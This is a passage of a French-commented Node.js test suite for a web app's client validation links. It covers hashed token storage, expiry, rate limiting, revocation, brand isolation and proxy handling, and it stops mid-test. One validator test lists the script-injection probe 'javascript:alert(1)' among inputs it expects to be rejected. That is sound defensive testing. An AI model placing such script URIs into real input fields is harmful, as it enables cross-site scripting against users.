// Lot 2b-2b (V-07) : liens de validation client.
// Données fictives uniquement, dossiers temporaires, aucun appel externe
// (serveur en mode démo ; le navigateur de test bloque tout hôte non local).
import { test, after } from "node:test";
import assert from "node:assert/strict";
import { createRequire } from "node:module";
import { spawnSync } from "node:child_process";
import fs from "node:fs";
import http from "node:http";
import os from "node:os";
import path from "node:path";
import { fileURLToPath } from "node:url";
import { lancerServeur, ouvrirSession, requete, secretAdmin, valeurCookie } from "./aide-session.js";
import * as liens from "../src/liens-validation.js";
import * as approbation from "../src/approbation.js";

const root = path.join(path.dirname(fileURLToPath(import.meta.url)), "..");
const tmp = fs.mkdtempSync(path.join(os.tmpdir(), "jurgenita-lot2b2b-"));
after(() => fs.rmSync(tmp, { recursive: true, force: true }));
const lire = (f) => fs.readFileSync(f, "utf8");
const FORMAT = /^v1\.[A-Za-z0-9_-]{22}\.[A-Za-z0-9_-]{43}$/;

// ===========================================================================
// Unitaires
// ===========================================================================
test("V-07 unitaire : format v1.<16 octets>.<32 octets>, enregistrement sans secret (empreinte SHA-256), comparaison", () => {
  const t = Date.UTC(2026, 0, 1);
  const { jeton, enregistrement: e } = liens.nouveauLien({ maintenant: t, jours: 30 });
  assert.match(jeton, FORMAT);
  const [, idPublic, secret] = jeton.split(".");
  assert.equal(Buffer.from(idPublic, "base64url").length, 16);
  assert.equal(Buffer.from(secret, "base64url").length, 32);
  assert.deepEqual(Object.keys(e).sort(), ["cree_le", "empreinte", "expire_le", "id_public", "version"]);
  assert.equal(e.id_public, idPublic);
  assert.match(e.empreinte, /^[0-9a-f]{64}$/);
  assert.ok(!JSON.stringify(e).includes(secret), "jamais le secret");
  assert.equal(Date.parse(e.expire_le) - Date.parse(e.cree_le), 30 * 86400_000);
  assert.equal(liens.correspond(e, liens.analyser(jeton), t), true);
  // Autre secret, autre identifiant, format abîmé : refus.
  const autre = liens.nouveauLien({ maintenant: t, jours: 30 }).jeton;
  assert.equal(liens.correspond(e, liens.analyser(`v1.${idPublic}.${autre.split(".")[2]}`), t), false);
  assert.equal(liens.correspond(e, liens.analyser(autre), t), false);
  for (const faux of [null, 42, "", jeton.slice(0, -1), `v2.${idPublic}.${secret}`, `${jeton}.x`, ` ${jeton}`, jeton.replace("v1.", "V1.")]) {
    assert.equal(liens.analyser(faux), null, String(faux));
  }
  assert.equal(liens.correspond(null, liens.analyser(jeton), t), false);
  assert.equal(liens.correspond({ ...e, empreinte: "zz" }, liens.analyser(jeton), t), false);
});

test("V-07 unitaire : expiration — refus à l'échéance exacte ; état sans secret", () => {
  const t = Date.UTC(2026, 0, 1);
  const { jeton, enregistrement: e } = liens.nouveauLien({ maintenant: t, jours: 1 });
  const a = liens.analyser(jeton);
  assert.equal(liens.correspond(e, a, t + 86400_000 - 1), true);
  assert.equal(liens.correspond(e, a, t + 86400_000), false, "expiré à l'échéance");
  assert.deepEqual(liens.etat(e, t), { actif: true, cree_le: e.cree_le, expire_le: e.expire_le, expire: false });
  assert.deepEqual(liens.etat(e, t + 86400_000), { actif: false, cree_le: e.cree_le, expire_le: e.expire_le, expire: true });
  assert.deepEqual(liens.etat(undefined), { actif: false, cree_le: null, expire_le: null, expire: false });
});

test("V-07 unitaire : JURGENITA_VALIDATION_JOURS — 30 par défaut, 1 à 90, toute autre valeur refusée", () => {
  assert.equal(liens.dureeJours({}), 30);
  assert.equal(liens.dureeJours({ JURGENITA_VALIDATION_JOURS: "" }), 30);
  assert.equal(liens.dureeJours({ JURGENITA_VALIDATION_JOURS: "1" }), 1);
  assert.equal(liens.dureeJours({ JURGENITA_VALIDATION_JOURS: " 90 " }), 90);
  for (const v of ["0", "91", "-1", "abc", "1.5", "30j", "1e2", "9999"]) assert.throws(() => liens.dureeJours({ JURGENITA_VALIDATION_JOURS: v }), /entre 1 et 90/, v);
});

test("V-07 unitaire : limitation — 60/min par adresse, réserve commune de 600/min, 10 liens invalides → 10 min de blocage", () => {
  let t = 0;
  const l = liens.creerLimiteurValidation({ maintenant: () => t });
  for (let i = 0; i < 60; i++) assert.equal(l.entrer("a").ok, true);
  const refus = l.entrer("a");
  assert.equal(refus.ok, false);
  assert.ok(refus.retryAfterS >= 1 && refus.retryAfterS <= 60);
  assert.equal(l.entrer("b").ok, true, "les autres adresses ne sont pas freinées");
  t += 60_000;
  assert.equal(l.entrer("a").ok, true, "fenêtre glissante");

  let u = 0;
  const r = liens.creerLimiteurValidation({ maintenant: () => u });
  for (let i = 0; i < 600; i++) assert.equal(r.entrer(`ip-${i % 20}`).ok, true);
  assert.equal(r.entrer("nouvelle").ok, false, "réserve commune épuisée");
  u += 60_000;
  assert.equal(r.entrer("nouvelle").ok, true);

  let v = 0;
  const b = liens.creerLimiteurValidation({ maintenant: () => v });
  for (let i = 0; i < 9; i++) { assert.equal(b.entrer("x").ok, true); b.invalide("x"); }
  assert.equal(b.entrer("x").ok, true, "9 liens invalides : pas encore bloquée");
  b.invalide("x");
  const bloque = b.entrer("x");
  assert.equal(bloque.ok, false);
  assert.equal(bloque.retryAfterS, 600);
  assert.equal(b.entrer("y").ok, true);
  v += 10 * 60_000 - 1;
  assert.equal(b.entrer("x").ok, false);
  v += 1;
  assert.equal(b.entrer("x").ok, true, "débloquée après 10 minutes");
  // Moins de 10 liens invalides par fenêtre de 10 minutes (un toutes les 70 s) : jamais de blocage.
  let w = 0;
  const e = liens.creerLimiteurValidation({ maintenant: () => w });
  for (let i = 0; i < 30; i++) { e.invalide("z"); w += 70_000; }
  assert.equal(e.entrer("z").ok, true);
});

test("V-07 unitaire : visibilité client — soumis au client ou décision du client seulement ; jamais une décision de l'agence", () => {
  const base = { plateforme: "Instagram", format: "Photo", sujet: "S", legende: "L", image_url: "https://img.example/a.jpg" };
  const approuvePar = (par, statut = "approuvé") => ({ ...base, statut, approbation: approbation.nouvelleApprobation(base, par) });
  const cas = [
    ["en validation", { ...base, statut: "en validation" }, true],
    ["approuvé par le client", approuvePar("client"), true],
    ["publié après approbation du client", approuvePar("client", "publié"), true],
    ["approuvé par l'agence seule", approuvePar("agence"), false],
    ["publié après approbation de l'agence", approuvePar("agence", "publié"), false],
    ["approbation du client périmée (contenu changé)", { ...approuvePar("client"), legende: "Autre" }, false],
    ["modifs demandées par le client", { ...base, statut: "modifs demandées", decision_client: { decision: "modifier", le: "2026-01-01T00:00:00.000Z" } }, true],
    ["modifs demandées posé par l'agence", { ...base, statut: "modifs demandées" }, false],
    ["modifs demandées par l'agence après une approbation du client", { ...base, statut: "modifs demandées", decision_client: { decision: "approuver", le: "x" } }, false],
    ["brouillon avec une ancienne décision du client", { ...base, statut: "brouillon", decision_client: { decision: "modifier", le: "x" } }, false],
    ["idée", { ...base, statut: "idée" }, false],
    ["échec", { ...approuvePar("client"), statut: "échec" }, false],
  ];
  for (const [nom, item, attendu] of cas) assert.equal(approbation.visibleParClient(item), attendu, nom);
});

test("V-07 unitaire : decision_client jamais accepté d'une requête ; effacé à chaque nouvel envoi au client (y compris retrait V-08)", () => {
  const base = { id: "a", plateforme: "Instagram", format: "Photo", sujet: "S", legende: "L", image_url: "", statut: "brouillon" };
  assert.equal("decision_client" in approbation.appliquerChangements(base, { decision_client: { decision: "approuver" }, sujet: "T" }), false, "champ injecté ignoré");
  const decide = { ...base, statut: "modifs demandées", decision_client: { decision: "modifier", le: "x" } };
  assert.equal(approbation.appliquerChangements(decide, { statut: "en validation" }).decision_client, null, "nouvel envoi : décision précédente effacée");
  assert.equal("decision_client" in approbation.appliquerChangements(decide, { legende: "M" }), false, "simple modification : rien n'est touché");
  const approuveClient = { ...base, statut: "approuvé", approbation: approbation.nouvelleApprobation(base, "client"), decision_client: { decision: "approuver", le: "x" } };
  const retrait = approbation.appliquerChangements(approuveClient, { legende: "Changée" });
  assert.equal(retrait.statut, "en validation", "retrait V-08 inchangé");
  assert.equal(retrait.approbation, null);
  assert.equal(retrait.decision_client, null, "renvoi au client : décision précédente effacée");
});

test("V-07 unitaire : image affichable — aucune ou https seulement", () => {
  for (const ok of [undefined, null, "", "https://img.example/a.jpg"]) assert.equal(approbation.imageAffichable(ok), true, String(ok));
  for (const ko of ["http://img.example/a.jpg", "HTTP://x", "data:image/png;base64,AAAA", "javascript:alert(1)", "//img.example/a.jpg", "https://", "https://a b"]) assert.equal(approbation.imageAffichable(ko), false, ko);
});

// ===========================================================================
// Serveur réel
// ===========================================================================
const H = { "x-jurgenita": "1" };
const PROXY = { JURGENITA_URL_PUBLIQUE: "https://jurgenita.example.test", JURGENITA_PROXY_DE_CONFIANCE: "127.0.0.1", JURGENITA_PROXY_PORT: "0" };

function lancer(nom, env = {}) {
  const d = path.join(tmp, nom);
  fs.mkdirSync(d, { recursive: true });
  const s = { d, secrets: path.join(d, "s"), runtime: path.join(d, "rt") };
  s.env = {
    ...process.env, PORT: "0", JURGENITA_DEMO: "1", JURGENITA_NO_SCHEDULER: "1", HOST: "",
    JURGENITA_RUNTIME_DIR: s.runtime, JURGENITA_SECRETS_DIR: s.secrets, JURGENITA_SECRETS_BACKUP_DIR: path.join(d, "sd"),
    META_ACCESS_TOKEN: "", META_IG_USER_ID: "", META_PAGE_ID: "", JURGENITA_ENV_MARQUE: "", TELEGRAM_BOT_TOKEN: "", GOOGLE_CLIENT_ID: "", GOOGLE_CLIENT_SECRET: "",
    TIKTOK_ACCESS_TOKEN: "", LINKEDIN_ACCESS_TOKEN: "", ANTHROPIC_API_KEY: "",
    JURGENITA_URL_PUBLIQUE: "", JURGENITA_PROXY_DE_CONFIANCE: "", JURGENITA_ALLOWED_HOSTS: "", JURGENITA_PROXY_PORT: "", JURGENITA_PROXY_HOST: "",
    JURGENITA_MARQUEUR_ADMIN: "", JURGENITA_VALIDATION_JOURS: "", ...env,
  };
  const proc = lancerServeur(process.execPath, ["server.js"], { cwd: root, env: s.env });
  let sortie = "";
  s.fin = new Promise((r) => proc.on("exit", (code) => r(code)));
  s.pret = new Promise((resolve, reject) => {
    proc.stdout.on("data", (c) => { sortie += c; const m = sortie.match(/http:\/\/[\d.]+:(\d+)/); if (m) resolve(`http://127.0.0.1:${m[1]}`); });
    proc.stderr.on("data", (c) => { sortie += c; });
    s.fin.then((code) => reject(Object.assign(new Error(`arrêt (code ${code}) : ${sortie}`), { code })));
  });
  s.pret.catch(() => {});
  s.proxyPort = s.pret.then(() => Number(sortie.match(/Point d'écoute du reverse proxy : \S+:(\d+)/)?.[1]));
  s.proxyPort.catch(() => {});
  s.sortie = () => sortie;
  s.arreter = () => { if (proc.exitCode === null) proc.kill(); return s.fin; };
  s.fichierAcces = (marque) => path.join(s.secrets, "brands", `${marque}.json`);
  s.calendrier = (marque) => path.join(s.runtime, "brands", marque, "calendar.json");
  return s;
}

// Administrateur (session) et client (X-Validation, sans session).
async function outils(base, s) {
  const cookie = await ouvrirSession(base, s.secrets);
  const admin = async (methode, chemin, corps, marque = "kora") => requete(base, methode, chemin, { headers: { ...H, cookie, "x-marque": marque }, corps });
  const client = async (jeton, corps, extra = {}) => requete(base, corps === undefined ? "GET" : "POST", "/api/validation", { headers: { ...H, ...(jeton === null ? {} : { "x-validation": jeton }), ...extra }, corps });
  const generer = async (marque = "kora") => {
    const r = await admin("POST", "/api/brand/validation-link", {}, marque);
    assert.equal(r.status, 200, r.texte);
    return { ...r.json, jeton: r.json.chemin.split("#")[1] };
  };
  // Contenu créé puis envoyé au client.
  const soumettre = async (marque = "kora", extra = {}) => {
    const c = await admin("POST", "/api/calendar", { date: "2027-01-10", heure: "10:00", plateforme: "Instagram", format: "Photo", sujet: `Sujet ${Math.random().toString(36).slice(2, 8)}`, legende: "Légende", image_url: "https://img.example/a.jpg", ...extra }, marque);
    assert.equal(c.status, 200, c.texte);
    const r = await admin("POST", "/api/calendar/update", { id: c.json.id, statut: "en validation" }, marque);
    assert.equal(r.status, 200, r.texte);
    return c.json.id;
  };
  return { cookie, admin, client, generer, soumettre };
}
const SANS_CACHE = (r, nom) => assert.equal(r.headers["cache-control"], "no-store", nom);

test("serveur V-07 : génération — lien en fragment, empreinte seule sur disque, aucun secret dans les journaux ; état sans secret ; durée configurée", async () => {
  const s = lancer("generation", { JURGENITA_VALIDATION_JOURS: "7" });
  try {
    const base = await s.pret;
    const o = await outils(base, s);
    const avant = Date.now();
    const g = await o.generer();
    assert.match(g.chemin, /^\/validation#v1\.[A-Za-z0-9_-]{22}\.[A-Za-z0-9_-]{43}$/);
    assert.equal(g.adresse, null, "sans adresse publique déclarée");
    assert.equal(g.actif, true);
    const jours = (Date.parse(g.expire_le) - avant) / 86400_000;
    assert.ok(jours > 6.99 && jours < 7.01, `${jours} jours`);
    const secret = g.jeton.split(".")[2];
    // Sur disque : empreinte seulement, dans le fichier d'accès de la marque (600).
    const acces = JSON.parse(lire(s.fichierAcces("kora")));
    assert.equal(acces.validation_lien.id_public, g.jeton.split(".")[1]);
    assert.match(acces.validation_lien.empreinte, /^[0-9a-f]{64}$/);
    const tout = (dossier) => fs.readdirSync(dossier, { recursive: true }).map((f) => path.join(dossier, f)).filter((f) => fs.statSync(f).isFile()).map(lire).join("\n");
    assert.ok(!tout(s.d).includes(secret), "secret absent de tous les fichiers (secrets, données, sauvegardes)");
    if (process.platform !== "win32") assert.equal(fs.statSync(s.fichierAcces("kora")).mode & 0o777, 0o600);
    // État : jamais le secret ni l'empreinte.
    const etat = await o.admin("GET", "/api/brand/validation-link");
    assert.deepEqual(Object.keys(etat.json).sort(), ["actif", "cree_le", "expire", "expire_le"]);
    assert.ok(!etat.texte.includes(secret) && !etat.texte.includes(acces.validation_lien.empreinte));
    // Utilisation, puis aucun secret dans le journal.
    assert.equal((await o.client(g.jeton)).status, 200);
    assert.equal((await o.client(`v1.${g.jeton.split(".")[1]}.${"A".repeat(43)}`)).status, 401);
    assert.ok(!s.sortie().includes(secret), "secret absent du journal");
  } finally { await s.arreter(); }
});

test("serveur V-07 : JURGENITA_VALIDATION_JOURS hors bornes → démarrage refusé", async () => {
  for (const v of ["0", "91", "abc"]) {
    const s = lancer(`jours-${v}`, { JURGENITA_VALIDATION_JOURS: v });
    assert.equal(await s.fin, 1, v);
    assert.match(s.sortie(), /JURGENITA_VALIDATION_JOURS doit être un nombre entier de jours entre 1 et 90/, v);
  }
});

test("serveur V-07 : rotation, révocation, expiration, marque supprimée → « Lien invalide ou expiré » (401), même message, aucune écriture", async () => {
  const s = lancer("cycle");
  try {
    const base = await s.pret;
    const o = await outils(base, s);
    const id = await o.soumettre();
    const a = await o.generer();
    assert.equal((await o.client(a.jeton)).status, 200);
    // Rotation : l'ancien lien est refusé aussitôt.
    const b = await o.generer();
    const refuse = await o.client(a.jeton);
    assert.equal(refuse.status, 401);
    assert.deepEqual(refuse.json, { erreur: "Lien invalide ou expiré" });
    SANS_CACHE(refuse, "refus");
    assert.equal((await o.client(b.jeton)).status, 200);
    // Révocation explicite.
    const rev = await o.admin("POST", "/api/brand/validation-link/revoke", {});
    assert.equal(rev.status, 200);
    assert.equal(rev.json.revoque, true);
    assert.equal(rev.json.actif, false);
    const apres = await o.client(b.jeton, { id, version: "x", decision: "approuver" });
    assert.equal(apres.status, 401);
    assert.deepEqual(apres.json, { erreur: "Lien invalide ou expiré" });
    assert.equal((await o.admin("POST", "/api/brand/validation-link/revoke", {})).json.revoque, false, "rien à révoquer");
    // Expiration (échéance passée dans le fichier d'accès).
    const c = await o.generer();
    const f = s.fichierAcces("kora");
    const v = JSON.parse(lire(f));
    fs.writeFileSync(f, JSON.stringify({ ...v, validation_lien: { ...v.validation_lien, expire_le: new Date(Date.now() - 1000).toISOString() } }), { mode: 0o600 });
    assert.deepEqual((await o.client(c.jeton)).json, { erreur: "Lien invalide ou expiré" });
    assert.equal((await o.admin("GET", "/api/brand/validation-link")).json.expire, true);
    // Marque supprimée : son lien ne donne plus accès à rien.
    const nouvelle = await o.admin("POST", "/api/brands", { nom: "Marque Fictive" });
    const m = nouvelle.json.id;
    const d = await o.generer(m);
    assert.equal((await o.client(d.jeton)).status, 200);
    assert.equal((await o.admin("POST", "/api/brands/delete", { id: m })).status, 200);
    assert.deepEqual((await o.client(d.jeton)).json, { erreur: "Lien invalide ou expiré" });
    // Aucune décision n'a été enregistrée.
    const item = (await o.admin("GET", "/api/data/calendar")).json.find((x) => x.id === id);
    assert.equal(item.statut, "en validation");
    assert.equal(item.decision_client, undefined);
  } finally { await s.arreter(); }
});

test("serveur V-07 : anciens chemins et anciens jetons → 410 générique, jamais réactivés ; ancien jeton effacé au prochain enregistrement, jamais au démarrage", async () => {
  const s0 = lancer("anciens");
  const base0 = await s0.pret;
  const o0 = await outils(base0, s0);
  await o0.admin("PUT", "/api/brand/connexions", { linkedin_org_id: "7" });
  await s0.arreter();
  // Fichier d'accès d'une installation antérieure : ancien jeton en clair.
  const f = s0.fichierAcces("kora");
  const ancien = "AncienJetonFictifValidation_0123456789";
  fs.writeFileSync(f, JSON.stringify({ ...JSON.parse(lire(f)), validation_token: ancien }), { mode: 0o600 });
  const avant = lire(f);
  const s = lancer("anciens");
  try {
    const base = await s.pret;
    assert.equal(lire(f), avant, "aucune écriture au démarrage");
    const o = await outils(base, s);
    for (const chemin of [`/validation/${ancien}`, "/validation/nimporte-quoi"]) {
      const r = await requete(base, "GET", chemin);
      assert.equal(r.status, 410, chemin);
      assert.match(r.texte, /Lien invalide ou expiré/);
      assert.ok(!r.texte.includes("Kora"), "aucune donnée");
      SANS_CACHE(r, chemin);
    }
    for (const methode of ["GET", "POST"]) {
      const r = await requete(base, methode, `/api/validation/${ancien}`, { headers: H, corps: methode === "POST" ? { id: "k1", version: "x", decision: "approuver" } : undefined });
      assert.equal(r.status, 410, methode);
      assert.deepEqual(r.json, { erreur: "Lien invalide ou expiré" });
    }
    assert.equal((await o.client(ancien)).status, 401, "l'ancien jeton n'est jamais accepté dans X-Validation");
    assert.equal((await o.admin("GET", "/api/brand/validation-link")).json.actif, false, "aucun lien actif déduit de l'ancien jeton");
    assert.ok(!s.sortie().includes(ancien), "ancien jeton masqué dans le journal");
    // Prochain enregistrement des accès : l'ancien jeton disparaît.
    assert.equal((await o.admin("PUT", "/api/brand/connexions", { linkedin_org_id: "8" })).status, 200);
    const apres = JSON.parse(lire(f));
    assert.equal(apres.validation_token, undefined);
    assert.equal(apres.linkedin_org_id, "8");
  } finally { await s.arreter(); }
});

test("serveur V-07 : cloisonnement — un lien n'ouvre qu'une marque (X-Marque, ?marque ignorés) ; X-Validation n'ouvre aucune route administrateur", async () => {
  const s = lancer("cloisons");
  try {
    const base = await s.pret;
    const o = await outils(base, s);
    const idResto = await o.soumettre("resto-afrik");
    const g = await o.generer("kora");
    for (const extra of [{ "x-marque": "resto-afrik" }, {}]) {
      const r = await requete(base, "GET", "/api/validation?marque=resto-afrik", { headers: { ...H, "x-validation": g.jeton, ...extra } });
      assert.equal(r.json.marque, "Maison Kora");
      assert.ok(!r.json.contenus.some((x) => x.id === idResto));
    }
    const vueResto = (await o.admin("GET", "/api/data/calendar", undefined, "resto-afrik")).json.find((x) => x.id === idResto);
    const croise = await o.client(g.jeton, { id: idResto, version: approbation.empreinte(vueResto), decision: "approuver" }, { "x-marque": "resto-afrik" });
    assert.equal(croise.status, 400, "contenu d'une autre marque introuvable");
    assert.equal((await o.admin("GET", "/api/data/calendar", undefined, "resto-afrik")).json.find((x) => x.id === idResto).statut, "en validation");
    // Routes administrateur : X-Validation (valide) ne remplace jamais la session.
    for (const [m, p, corps] of [["GET", "/api/data/calendar"], ["GET", "/api/status"], ["GET", "/api/brand/validation-link"], ["POST", "/api/brand/validation-link", {}], ["POST", "/api/brand/validation-link/revoke", {}], ["POST", "/api/calendar/update", { id: idResto, statut: "approuvé" }], ["GET", "/api/data/brands"]]) {
      const r = await requete(base, m, p, { headers: { ...H, "x-validation": g.jeton }, corps });
      assert.ok(r.status === 401 || (p === "/api/status" && r.status === 200 && JSON.stringify(r.json) === '{"disponible":true}'), `${m} ${p} : ${r.status}`);
    }
    assert.equal((await o.client(g.jeton)).status, 200, "lien toujours actif (rien n'a été révoqué)");
  } finally { await s.arreter(); }
});

test("serveur V-07 : visibilité et décisions — contenus de l'agence invisibles ; décision client marquée ; images http refusées à l'envoi et à l'approbation ; V-08 préservé", async () => {
  const s = lancer("visibilite");
  try {
    const base = await s.pret;
    const o = await outils(base, s);
    const g = await o.generer();
    const vue = async () => (await o.client(g.jeton)).json.contenus;
    // Approuvé par l'agence seule, et « modifs demandées » posé par l'agence : invisibles.
    const agence = (await o.admin("POST", "/api/calendar", { date: "2027-01-11", plateforme: "Facebook", format: "Post", sujet: "Interne agence" })).json.id;
    await o.admin("POST", "/api/calendar/update", { id: agence, statut: "approuvé" });
    const modifsAgence = (await o.admin("POST", "/api/calendar", { date: "2027-01-12", plateforme: "Facebook", format: "Post", sujet: "Modifs agence" })).json.id;
    await o.admin("POST", "/api/calendar/update", { id: modifsAgence, statut: "modifs demandées" });
    let ids = (await vue()).map((x) => x.id);
    assert.ok(!ids.includes(agence) && !ids.includes(modifsAgence));
    assert.ok((await vue()).every((x) => !("approbation" in x) && !("decision_client" in x)), "champs internes jamais exposés");
    // Décision du client : visible, marquée comme telle ; nouvel envoi → nouveau cycle.
    const id = await o.soumettre();
    const x = (await vue()).find((c) => c.id === id);
    assert.equal((await o.client(g.jeton, { id, version: x.version, decision: "modifier", commentaire: "Plus court" })).status, 200);
    let item = (await o.admin("GET", "/api/data/calendar")).json.find((c) => c.id === id);
    assert.equal(item.decision_client.decision, "modifier");
    assert.equal((await vue()).find((c) => c.id === id).commentaire_client, "Plus court");
    await o.admin("POST", "/api/calendar/update", { id, legende: "Plus court", statut: "en validation" });
    item = (await o.admin("GET", "/api/data/calendar")).json.find((c) => c.id === id);
    assert.equal(item.decision_client, null, "décision précédente effacée au nouvel envoi");
    const y = (await vue()).find((c) => c.id === id);
    assert.equal((await o.client(g.jeton, { id, version: y.version, decision: "approuver" })).status, 200);
    assert.equal((await vue()).find((c) => c.id === id).statut, "approuvé");
    // decision_client injecté par l'administrateur : refusé (champ inconnu), jamais enregistré.
    const injection = await o.admin("POST", "/api/calendar/update", { id: agence, decision_client: { decision: "approuver" } });
    assert.equal(injection.status, 400);
    // Image http : envoi au client refusé.
    const http1 = (await o.admin("POST", "/api/calendar", { date: "2027-01-13", plateforme: "Instagram", format: "Photo", sujet: "Visuel http", image_url: "http://img.example/x.jpg" })).json.id;
    const envoi = await o.admin("POST", "/api/calendar/update", { id: http1, statut: "en validation" });
    assert.equal(envoi.status, 400);
    assert.match(envoi.json.erreur, /https/);
    // Contenu approuvé par le client puis image changée en http : retrait V-08 vers « en validation » refusé aussi.
    const retrait = await o.admin("POST", "/api/calendar/update", { id, image_url: "http://img.example/y.jpg" });
    assert.equal(retrait.status, 400);
    assert.equal((await o.admin("GET", "/api/data/calendar")).json.find((c) => c.id === id).statut, "approuvé", "rien n'a été modifié");
    // Donnée ancienne (déjà « en validation » avec une image http) : approbation refusée, modification permise.
    const f = s.calendrier("kora");
    const cal = JSON.parse(lire(f));
    cal.push({ id: "ancien-http", date: "2027-01-14", heure: "10:00", plateforme: "Instagram", format: "Photo", sujet: "Ancien http", legende: "L", image_url: "http://img.example/z.jpg", statut: "en validation" });
    fs.writeFileSync(f, JSON.stringify(cal));
    const z = (await vue()).find((c) => c.id === "ancien-http");
    const refusImg = await o.client(g.jeton, { id: "ancien-http", version: z.version, decision: "approuver" });
    assert.equal(refusImg.status, 409);
    assert.match(refusImg.json.erreur, /visuel ne peut pas être affiché/);
    assert.equal((await o.client(g.jeton, { id: "ancien-http", version: z.version, decision: "modifier", commentaire: "Visuel absent" })).status, 200);
    // V-08 : version périmée → 409, rien n'est enregistré.
    const id2 = await o.soumettre();
    const v2 = (await vue()).find((c) => c.id === id2);
    await o.admin("POST", "/api/calendar/update", { id: id2, legende: "Changée" });
    assert.equal((await o.client(g.jeton, { id: id2, version: v2.version, decision: "approuver" })).status, 409);
    assert.equal((await o.admin("GET", "/api/data/calendar")).json.find((c) => c.id === id2).decision_client, undefined);
    // Seules deux décisions, seulement sur « en validation ».
    const v3 = (await vue()).find((c) => c.id === id2);
    assert.equal((await o.client(g.jeton, { id: id2, version: v3.version, decision: "publier" })).status, 400);
    assert.equal((await o.client(g.jeton, { id: agence, version: "x", decision: "approuver" })).status, 400);
  } finally { await s.arreter(); }
});

// Requête dont le corps est envoyé en deux temps : `entre` s'exécute pendant l'attente.
function requeteLente(base, entetes, corps, entre) {
  const u = new URL("/api/validation", base);
  const texte = JSON.stringify(corps);
  return new Promise((resolve, reject) => {
    const req = http.request({ host: u.hostname, port: u.port, method: "POST", path: u.pathname, headers: { ...entetes, "content-type": "application/json", "content-length": Buffer.byteLength(texte) } }, (res) => {
      let data = "";
      res.on("data", (c) => (data += c));
      res.on("end", () => resolve({ status: res.statusCode, json: JSON.parse(data || "{}") }));
    });
    req.on("error", reject);
    req.write(texte.slice(0, 5));
    setTimeout(async () => {
      try { await entre(); } catch (err) { reject(err); return; }
      req.end(texte.slice(5));
    }, 200);
  });
}

test("serveur V-07 : révocation, nouveau lien ou suppression de la marque PENDANT l'envoi d'une décision → refus, rien n'est écrit", async () => {
  const s = lancer("concurrence");
  try {
    const base = await s.pret;
    const o = await outils(base, s);
    for (const [nom, action, marque] of [
      ["révocation", () => o.admin("POST", "/api/brand/validation-link/revoke", {}), "kora"],
      ["nouveau lien", () => o.generer(), "kora"],
      ["suppression de la marque", null, null],
    ]) {
      let m = marque;
      let agir = action;
      if (!m) {
        m = (await o.admin("POST", "/api/brands", { nom: `Concurrence ${Math.random().toString(36).slice(2, 6)}` })).json.id;
        agir = async () => assert.equal((await o.admin("POST", "/api/brands/delete", { id: m })).status, 200);
      }
      const id = await o.soumettre(m);
      const g = await o.generer(m);
      const x = (await o.client(g.jeton)).json.contenus.find((c) => c.id === id);
      const r = await requeteLente(base, { ...H, "x-validation": g.jeton }, { id, version: x.version, decision: "approuver" }, agir);
      assert.equal(r.status, 401, nom);
      assert.deepEqual(r.json, { erreur: "Lien invalide ou expiré" }, nom);
      if (m !== marque) {
        assert.ok(!(await o.admin("GET", "/api/data/brands")).json.some((b) => b.id === m), "marque supprimée");
        const cal = s.calendrier(m);
        if (fs.existsSync(cal)) assert.equal(JSON.parse(lire(cal)).find((c) => c.id === id)?.statut, "en validation", `${nom} : rien n'est écrit`);
      } else {
        const item = (await o.admin("GET", "/api/data/calendar", undefined, m)).json.find((c) => c.id === id);
        assert.equal(item.statut, "en validation", `${nom} : rien n'est écrit`);
        assert.equal(item.decision_client, undefined, nom);
      }
    }
    // Témoin : sans changement pendant l'envoi, la décision est enregistrée.
    const id = await o.soumettre();
    const g = await o.generer();
    const x = (await o.client(g.jeton)).json.contenus.find((c) => c.id === id);
    assert.equal((await requeteLente(base, { ...H, "x-validation": g.jeton }, { id, version: x.version, decision: "approuver" }, async () => {})).status, 200);
  } finally { await s.arreter(); }
});

test("serveur V-07 : limitation — 10 liens invalides → adresse bloquée (429, Retry-After), même avec un lien valide ; en-têtes no-store", async () => {
  const s = lancer("limites");
  try {
    const base = await s.pret;
    const o = await outils(base, s);
    const g = await o.generer();
    for (let i = 0; i < 10; i++) {
      const r = await o.client(`v1.${"A".repeat(22)}.${String(i).padStart(43, "B")}`);
      assert.equal(r.status, 401, `essai ${i + 1}`);
    }
    const bloque = await o.client(g.jeton);
    assert.equal(bloque.status, 429);
    assert.ok(Number(bloque.headers["retry-after"]) > 500, "environ 10 minutes");
    SANS_CACHE(bloque, "429");
    assert.ok(!JSON.stringify(bloque.json).includes("Kora"));
    // L'administrateur n'est pas touché.
    assert.equal((await o.admin("GET", "/api/data/calendar")).status, 200);
  } finally { await s.arreter(); }
});

test("serveur V-07 : 60 requêtes par minute et par adresse → 429 à la 61e", async () => {
  const s = lancer("debit");
  try {
    const base = await s.pret;
    const o = await outils(base, s);
    const g = await o.generer();
    const statuts = [];
    for (let i = 0; i < 61; i++) statuts.push((await o.client(g.jeton)).status);
    assert.deepEqual(statuts.slice(0, 60), Array(60).fill(200));
    assert.equal(statuts[60], 429);
  } finally { await s.arreter(); }
});

// Reverse proxy de test (Host public, X-Forwarded-Proto: https, X-Forwarded-For du visiteur simulé).
function demarrerProxy(port) {
  const proxy = http.createServer((req, res) => {
    const headers = { ...req.headers, host: "jurgenita.example.test", "x-forwarded-proto": "https", "x-forwarded-for": req.headers["x-client-simule"] || req.socket.remoteAddress };
    delete headers["x-client-simule"];
    const amont = http.request({ host: "127.0.0.1", port, method: req.method, path: req.url, headers }, (r) => { res.writeHead(r.statusCode, r.headers); r.pipe(res); });
    amont.on("error", () => res.writeHead(502).end());
    req.pipe(amont);
  });
  return new Promise((r) => proxy.listen(0, "127.0.0.1", () => r({ base: `http://127.0.0.1:${proxy.address().port}`, fermer: () => new Promise((f) => proxy.close(f)) })));
}

test("serveur V-07 : derrière le reverse proxy — adresse publique du lien, espace du client par le proxy, limitation par adresse réelle du visiteur", async () => {
  const s = lancer("proxy", PROXY);
  const base = await s.pret;
  const p = await demarrerProxy(await s.proxyPort);
  try {
    const o = await outils(base, s);
    const g = await o.generer();
    assert.equal(g.adresse, `https://jurgenita.example.test${g.chemin}`);
    const page = await requete(p.base, "GET", "/validation");
    assert.equal(page.status, 200);
    SANS_CACHE(page, "page");
    const viaProxy = await requete(p.base, "GET", "/api/validation", { headers: { ...H, "x-validation": g.jeton, "x-client-simule": "203.0.113.7" } });
    assert.equal(viaProxy.status, 200, viaProxy.texte);
    assert.equal(viaProxy.json.marque, "Maison Kora");
    // Un visiteur bloqué ne bloque pas les autres.
    for (let i = 0; i < 10; i++) await requete(p.base, "GET", "/api/validation", { headers: { ...H, "x-validation": `v1.${"C".repeat(22)}.${String(i).padStart(43, "D")}`, "x-client-simule": "203.0.113.66" } });
